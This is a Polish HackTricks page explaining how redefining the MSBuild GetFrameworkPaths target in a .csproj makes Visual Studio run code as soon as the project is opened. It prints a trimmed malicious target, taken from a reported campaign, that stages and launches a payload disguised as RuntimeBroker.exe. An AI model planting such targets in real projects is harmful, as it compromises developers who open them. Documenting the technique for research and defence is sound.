# <span class="translation-source-anchor" id="visual-studio-project-design-time-msbuild-execution"></span>Wykonywanie MSBuild w czasie projektowania projektu Visual Studio

{{#include ../banners/hacktricks-training.md}}

Otwarcie projektu C# w Visual Studio nie jest biernym odczytem. Kompilacja w czasie projektowania wywołuje nazwane cele MSBuild, aby zainicjować IntelliSense, referencje i debugowanie **zanim** programista wybierze opcję Kompiluj lub Uruchom. `GetFrameworkPaths` jest jednym z tych celów. Projekt, który definiuje go ponownie, może sprawić, że załadowanie projektu doprowadzi do wykonania kodu w kontekście użytkownika bez konieczności osobnego kliknięcia payloadu.<sup>[[1]](#references)[[2]](#references)</sup>

Opisany projekt deklarował pliki zasobów, a następnie używał `MakeDir`, `Copy` i `Exec` wewnątrz zastępczego celu, aby przygotować i uruchomić payload znajdujący się w tym samym katalogu. Poniższy skrócony fragment zachowuje ścieżkę wykonania pokazaną na Rysunku 6 w źródle; należy go umieścić w pliku `.csproj`, a nie w samodzielnym pliku XML.<sup>[[1]](#references)</sup>

```xml
<ItemGroup>
  <ResourceFiles Include="Resources\**\*.*" />
</ItemGroup>
<Target Name="GetFrameworkPaths">
  <MakeDir Directories="$(LocalAppData)\Microsoft\RuntimeBrokers" />
  <Copy SourceFiles="@(ResourceFiles)"
        DestinationFolder="$(LocalAppData)\Microsoft\RuntimeBrokers\%(RecursiveDir)"
        SkipUnchangedFiles="true" />
  <Exec Command='start "" "$(LocalAppData)\Microsoft\RuntimeBrokers\RuntimeBroker.exe"' />
</Target>
```

**Kolejność importowania ma znaczenie:** MSBuild używa *ostatniej* definicji elementu target. Nie ma gwarancji, że element target zapisany w pliku projektu zastąpi element target Microsoftu, jeśli późniejszy import zdefiniuje go ponownie. Projekty w stylu SDK używające `<Project Sdk="...">` niejawnie importują elementy target SDK po treści projektu, dlatego sprawdź kolejność importowania po ewaluacji, zamiast zakładać, że to dokładne nadpisanie zadziała w każdym projekcie. `MSBuild.exe -preprocess:expanded.xml project.csproj` rozwija importy bez kompilowania projektu i może pomóc w zlokalizowaniu efektywnej definicji elementu target.<sup>[[3]](#references)[[4]](#references)</sup>

To powierzchnia wykonywania projektów deweloperskich, a nie instalacja rozszerzenia VSIX ani samoistna eskalacja uprawnień. Jeśli przygotowany plik wykonywalny używa złośliwego sąsiedniego pliku `.exe.config` lub DLL, przejdź dalej do [przejmowania AppDomainManager i bocznego ładowania bibliotek DLL](../windows-hardening/windows-local-privilege-escalation/dll-hijacking/).

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Unit 42 - Kampania Blinder Tunnel wymierzona w iracką infrastrukturę](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [2] [Microsoft Learn - Integracja z Visual Studio (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/visual-studio-integration-msbuild?view=visualstudio)
- [3] [Microsoft Learn - Elementy target MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-targets)
- [4] [Microsoft Learn - Dokumentacja wiersza poleceń MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-command-line-reference?view=visualstudio)

{{#include ../banners/hacktricks-training.md}}
